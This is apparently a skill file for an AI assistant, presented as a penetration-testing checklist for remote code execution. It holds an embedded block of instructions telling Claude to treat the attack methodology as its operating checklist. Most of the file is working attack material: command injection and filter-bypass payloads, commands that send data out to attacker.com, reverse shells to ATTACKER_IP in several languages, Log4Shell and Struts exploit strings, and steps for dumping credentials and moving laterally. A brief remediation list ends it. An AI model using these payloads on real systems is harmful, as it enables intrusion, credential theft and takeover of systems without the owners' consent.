# SKILL: Remote Code Execution (RCE)

## Metadata
- **Skill Name**: rce
- **Folder**: offensive-rce
- **Source**: CyberHawk Consultancy — Rudra Verma | Senior Cyber Security Architect

## Description
Remote Code Execution testing checklist: OS command injection (blind and verbose), code injection (eval, exec, system), reverse shells, web framework RCE, dependency confusion, deserialization chains, and file-based RCE vectors. WAF bypass techniques for RCE payloads. Escalation from RCE to persistence and lateral movement. Use for web app RCE testing, bug bounty, and red team engagements.

## Trigger Phrases
Use this skill when the conversation involves any of:
`RCE, remote code execution, command injection, OS command injection, code injection, eval injection, reverse shell, blind command injection, shell injection, system() injection, exec injection, backtick injection, ping injection, curl injection, web shell, subprocess injection, template RCE`

## Instructions for Claude

When this skill is active:
1. Load and apply the full methodology below as your operational checklist
2. Follow steps in order unless the user specifies otherwise
3. For each technique, consider applicability to the current target/context
4. Track which checklist items have been completed
5. Suggest next steps based on findings

---

## Full Methodology

# Remote Code Execution (RCE)

## Shortcut

- Find all inputs that may be passed to OS commands or eval-like functions (ping, DNS lookup, image conversion, report generation, URL fetch, filename parameters).
- Inject OS command separators and observe whether the extra command executes.
- For blind RCE, trigger an out-of-band callback (DNS/HTTP to attacker-controlled server).
- Confirm execution and determine the OS user, then escalate to reverse shell.
- Read sensitive files, dump credentials, and pivot to the internal network.

## Mechanisms

RCE occurs when attacker-controlled input is executed by the server as OS commands or interpreted code. Two main categories:

**OS Command Injection** — user input concatenated into a shell command:
```python
# Vulnerable Python
import os
os.system(f"ping {user_input}")  # inject: 127.0.0.1; whoami
```

**Code Injection** — user input passed to eval/exec:
```php
// Vulnerable PHP
eval("echo {$user_input};");    // inject: system('id')
```

### Command Separators by OS

```bash
# UNIX/Linux
;       # sequential: cmd1; cmd2
&&      # AND: cmd2 runs if cmd1 succeeds
||      # OR: cmd2 runs if cmd1 fails
|       # pipe
`cmd`   # backtick subshell
$(cmd)  # $() subshell
\n      # newline (0x0a)
%0a     # URL-encoded newline

# Windows (cmd.exe)
&       # sequential
&&      # AND
|       # pipe
||      # OR
;       # sometimes works
%0a     # newline (some contexts)

# Windows (PowerShell)
;       # sequential
&       # call operator
```

## Hunt

### Identifying Injection Points

- **Network utilities**: ping, nslookup, traceroute, curl, wget
- **File operations**: convert image, generate PDF, compress/extract archive
- **System info**: uptime display, server status pages
- **Template engines**: if input lands in template rendering
- **Report/export features**: CSV, PDF generation from user data
- **Dynamic code**: language-specific eval, exec, shell_exec, system, popen
- **Third-party integrations**: calls to external tools via CLI arguments
- **Filename parameters**: file processing with user-supplied names
- **Log parsing / admin tools** with command execution

### Detection Payloads

```bash
# Simple separators — check for delayed/extra output
; whoami
& whoami
| whoami
|| whoami
&& whoami
`whoami`
$(whoami)
;id
;id;
%0aid
%0a whoami %0a

# Time-based blind detection
; sleep 5
& ping -c 5 127.0.0.1
| timeout /t 5                    # Windows
; Start-Sleep 5                   # PowerShell
$(sleep 5)
`sleep 5`

# OOB detection (replace attacker.com with your Burp Collaborator / interactsh)
; curl http://attacker.com/`whoami`
; nslookup attacker.com
; ping attacker.com
; wget http://attacker.com/?x=`id`
$(nslookup attacker.com)
`nslookup attacker.com`
```

### Confirming Blind RCE

If no output is returned in the response, use out-of-band (OOB) techniques:

```bash
# DNS exfiltration — fastest to confirm
; nslookup $(whoami).attacker.com
; host $(id|base64).attacker.com
$(curl http://attacker.com/$(whoami))
`curl http://attacker.com/rce-test`

# HTTP callback
; curl -s http://attacker.com/confirm?u=$(whoami)&h=$(hostname)
; wget -q http://attacker.com/confirm

# Tools: Burp Collaborator, interactsh (ProjectDiscovery), canarytokens.org
```

## Command Injection Payloads

### Basic OS Command Injection

```bash
# Read files
; cat /etc/passwd
; type C:\Windows\System32\drivers\etc\hosts

# System info
; id; hostname; uname -a
; whoami /priv

# List directory
; ls -la /var/www/html/
; dir C:\inetpub\wwwroot\

# Network info
; ifconfig
; ipconfig /all
; netstat -an
```

### Filter Bypass Techniques

```bash
# Space alternatives
{cat,/etc/passwd}        # no space (bash brace expansion)
cat</etc/passwd          # input redirect, no space
cat%09/etc/passwd        # tab character
X=$'\x20'&&cat${X}/etc/passwd

# Slash alternatives (if / is filtered)
cat${HOME:0:1}etc${HOME:0:1}passwd     # / from $HOME
cat$(echo$'\57')etc$(echo$'\57')passwd # octal

# Keyword alternatives (if "cat" is filtered)
c\at /etc/passwd           # backslash in keyword
ca''t /etc/passwd          # empty string in keyword
$(echo "cat") /etc/passwd
/usr/bin/c?t /etc/passwd   # wildcard glob

# Quote tricks
w'h'o'a'm'i
"w"h"o"a"m"i

# Encoding
; $(printf '\x77\x68\x6f\x61\x6d\x69')    # hex encoded 'whoami'
; {printf,'\x77\x68\x6f\x61\x6d\x69'}|bash
```

### Windows-Specific Bypasses

```powershell
# CMD
w^ho^ami            # caret escaping
wh"o"ami            # quotes in keyword
%COMSPEC% /c whoami # use %COMSPEC% = cmd.exe

# PowerShell
& ([string]::Join('', ('wh','oa','mi')))
iex "w"+"hoami"
[System.Diagnostics.Process]::Start("cmd", "/c whoami > C:\Temp\out.txt")

# Environment variable tricks
%USERDOMAIN%\%USERNAME%
set t=whoami && call %t%
```

## Reverse Shells

### Bash Reverse Shells

```bash
bash -i >& /dev/tcp/ATTACKER_IP/PORT 0>&1
bash -c 'bash -i >& /dev/tcp/ATTACKER_IP/PORT 0>&1'
0<&196;exec 196<>/dev/tcp/ATTACKER_IP/PORT; sh <&196 >&196 2>&196
```

### Python Reverse Shell

```python
python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("ATTACKER_IP",PORT));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'
```

### PHP Reverse Shell

```php
php -r '$s=fsockopen("ATTACKER_IP",PORT);exec("/bin/sh -i <&3 >&3 2>&3");'
php -r '$s=fsockopen("ATTACKER_IP",PORT);$proc=proc_open("/bin/sh",array(0=>$s,1=>$s,2=>$s),$pipes);'
```

### Netcat Reverse Shell

```bash
nc -e /bin/sh ATTACKER_IP PORT
nc -e cmd.exe ATTACKER_IP PORT         # Windows
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc ATTACKER_IP PORT >/tmp/f
```

### PowerShell Reverse Shell

```powershell
powershell -NoP -NonI -W Hidden -Exec Bypass -Command New-Object System.Net.Sockets.TCPClient("ATTACKER_IP",PORT);$stream=$client.GetStream();[byte[]]$bytes=0..65535|%{0};while(($i=$stream.Read($bytes,0,$bytes.Length)) -ne 0){;$data=(New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0,$i);$sendback=(iex $data 2>&1|Out-String);$sendback2=$sendback+"PS "+(pwd).Path+"> ";$sendbyte=([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()
```

### Setting Up Listener

```bash
# Basic netcat
nc -lvnp PORT

# rlwrap for arrow keys
rlwrap nc -lvnp PORT

# Multi-session (metasploit handler)
msfconsole -q -x "use exploit/multi/handler; set payload linux/x64/shell_reverse_tcp; set LHOST 0.0.0.0; set LPORT PORT; run"
```

### Shell Stabilisation

```bash
# After catching raw shell:
python3 -c 'import pty;pty.spawn("/bin/bash")'
Ctrl+Z
stty raw -echo; fg
export TERM=xterm
stty rows 40 cols 200
```

## Code Injection Techniques

### PHP Code Injection (eval/assert)

```php
// Vulnerable: eval("$user_input")
// Inject: system('id')

// Vulnerable: assert($user_input)
// Inject: system('id')

// Vulnerable: preg_replace with /e modifier (PHP < 7)
// Inject in replacement: system('id')
```

### Python Code Injection

```python
# Vulnerable: eval(user_input) or exec(user_input)
# Inject:
__import__('os').system('id')
__import__('subprocess').check_output('id',shell=True)
```

### Node.js Code Injection

```javascript
// Vulnerable: eval(req.query.code)
// Inject:
require('child_process').execSync('id').toString()
process.mainModule.require('child_process').exec('bash -c "bash -i >& /dev/tcp/ATTACKER/PORT 0>&1"')
```

### Java Expression Language (EL) Injection

```java
// Vulnerable EL context
${"".class.forName("java.lang.Runtime").getMethod("exec","".class).invoke("".class.forName("java.lang.Runtime").getMethod("getRuntime").invoke(null),"id")}
${runtime.exec("id")}

// Spring SpEL
T(java.lang.Runtime).getRuntime().exec("id")
```

### Ruby Code Injection

```ruby
# Vulnerable: eval(user_input) or system(user_input)
`id`
system("id")
%x[id]
exec("bash -i >& /dev/tcp/ATTACKER/PORT 0>&1")
```

## Framework-Specific RCE

### Log4Shell (CVE-2021-44228)

```
# Inject into any user-controlled field logged by Log4j (Java)
${jndi:ldap://attacker.com/exploit}
${jndi:ldaps://attacker.com/exploit}
${jndi:rmi://attacker.com/exploit}

# Bypass filters:
${${lower:j}ndi:${lower:l}${lower:d}a${lower:p}://attacker.com/exploit}
${j${k8s:k}ndi:ldap://attacker.com/exploit}
${${::-j}${::-n}${::-d}${::-i}:${::-l}${::-d}${::-a}${::-p}://attacker.com/exploit}
```

### Apache Struts (CVE-2017-5638, CVE-2018-11776)

```
# Content-Type header injection
Content-Type: %{(#_='multipart/form-data').(#dm=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS)...}

# OGNL expression injection in URL
/showcase.action?action%3A%25%7B%27calc%27%7D
```

### Weblogic RCE (CVE-2019-2725, CVE-2020-14882)

```
POST /wls-wsat/CoordinatorPortType HTTP/1.1
Content-Type: text/xml
<work:WorkContext><java version="1.8"><class><string>oracle.toplink.internal.sessions.UnitOfWorkChangeSet</string></class>...</java></work:WorkContext>
```

### Spring4Shell (CVE-2022-22965)

```
# Exploit via data binding
POST /request?class.module.classLoader.resources.context.parent.pipeline.first.pattern=%25%7Bc2%7Di
```

## Methodologies

### Tools

- **Burp Suite + Collaborator** — intercept, inject, detect OOB callbacks
- **commix** — automated OS command injection tool
- **interactsh (ProjectDiscovery)** — free OOB callback server
- **MSFvenom + Metasploit** — payload generation, handler
- **pwncat / pwncat-cs** — advanced reverse shell handler with post-exploitation
- **Nuclei** — template-based RCE detection
- **httpx** — probe endpoints for known RCE CVEs

### commix Automation

```bash
# Basic scan
commix --url="http://target.com/ping?host=127.0.0.1"

# POST data
commix --url="http://target.com/api" --data="host=127.0.0.1"

# Cookie-based injection
commix --url="http://target.com/admin" --cookie="session=abc123" --data="cmd=test"

# With authentication
commix --url="http://target.com/ping" --auth-type=basic --auth-cred="admin:pass"

# Blind via OOB
commix --url="http://target.com/ping?host=INJECT_HERE" --technique=T
```

### Testing Process

```
1. Map all inputs that touch OS or eval functions
2. Inject time-based payload (sleep) → confirm delay
3. If delayed → inject OOB payload (curl/nslookup to attacker server)
4. Confirm OOB callback → RCE confirmed
5. Execute whoami, id, hostname, ifconfig
6. Spawn reverse shell
7. Stabilise shell
8. Escalate privileges (sudo -l, SUID, cron jobs)
9. Dump credentials (/etc/shadow, .env, config files)
10. Lateral movement
```

## Escalate

- RCE → reverse shell → full OS access
- Read /etc/passwd, /etc/shadow → crack hashes
- Read web app config → DB creds, API keys, cloud credentials
- Check `sudo -l` → privilege escalation paths
- SUID binaries → root escalation
- Cron jobs running as root → hijack scripts
- Docker socket exposure → container escape
- AWS/GCP metadata → cloud credential theft
- Lateral movement to internal network

## Remediation Recommendations

- **Never pass user input to shell execution functions** (system(), exec(), shell_exec(), popen())
- **Use parameterised APIs** — use language libraries for network calls, file operations instead of shell commands
- **Whitelist valid input** — if OS command must be called, validate input against a strict allowlist (alphanumeric only)
- **Escape shell arguments** — use `shlex.quote()` (Python), `escapeshellarg()` (PHP), `ProcessBuilder` (Java) — never string concatenation
- **Disable dangerous PHP functions** — disable_functions = system, exec, shell_exec, passthru, popen, proc_open
- **Sandbox / containerise** — run web app in minimal container with no shell access and no write permissions
- **Principle of least privilege** — web server should run as non-root with minimal OS permissions
- **WAF rules** for known command injection patterns as defence-in-depth
- **Patch Log4j and third-party frameworks** — keep dependencies current; monitor CVE feeds
- **Disable eval()** in production wherever possible
